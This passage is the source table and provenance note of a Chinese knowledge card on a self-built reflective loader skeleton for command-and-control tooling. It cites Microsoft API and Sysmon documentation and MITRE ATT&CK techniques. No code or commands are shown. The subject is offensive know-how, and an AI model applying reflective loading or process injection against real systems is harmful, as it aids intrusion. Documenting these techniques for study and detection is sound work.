| LoadLibraryA / GetProcAddress / VirtualAlloc / VirtualProtect / FlushInstructionCache | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-loadlibrarya>；<https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-getprocaddress>；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc>；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect>；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> | 在线文档，2026-12-22 取得 | 文档 CC BY 4.0 |
| CreateThread；Process Mitigation Policies（ACG/CFG） | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread>；<https://learn.microsoft.com/en-us/windows/win32/procthread/process-mitigation-policies> | 在线文档，2026-12-22 取得 | 文档 CC BY 4.0 |
| Sysmon（事件 7/8/10/11 与配置） | Microsoft（Sysinternals） | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon>；<https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | 在线文档，2026-12-22 取得 | 官方文档条款以页面为准 |
| MITRE ATT&CK：T1620 Reflective Code Loading；T1055 Process Injection；T1027 Obfuscated Files or Information | The MITRE Corporation | <https://attack.mitre.org/techniques/T1620/>；<https://attack.mitre.org/techniques/T1055/>；<https://attack.mitre.org/techniques/T1027/> | 页面版本以官方站点为准，2026-12-22 取得 | CC BY-SA 4.0（编号与名称仅作出处标注） |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads>；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以 `cl` 输出为准） | 官方文档与工具许可见对应页面 |

### 本卡出处

来源：《自研 UDRL 导出骨架（R-C2X-92）》（发布者：CyberSecurityKnowledgeFramework 项目），原始地址：库内 `知识库/网络流量/控制通道与远程任务/代码卡/framework/UDRL导出骨架.md`；版本：R-C2X-92 首次撰写，无上游版本；取得日期：2026-12-22；许可：MIT（项目补写）。本卡 C++17 源码、JSON 示例与说明文字为项目原创补写，未复制上游反射加载器源码；文中 Microsoft 产品名称、API 名、事件编号、ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对。本卡为静态撰写与文档核对，未编译、未运行、未采集实机事件，证据状态为 `文档核对`；文中不包含真实 C2 地址、令牌、凭据、密钥、样本二进制与真实恶意代码。
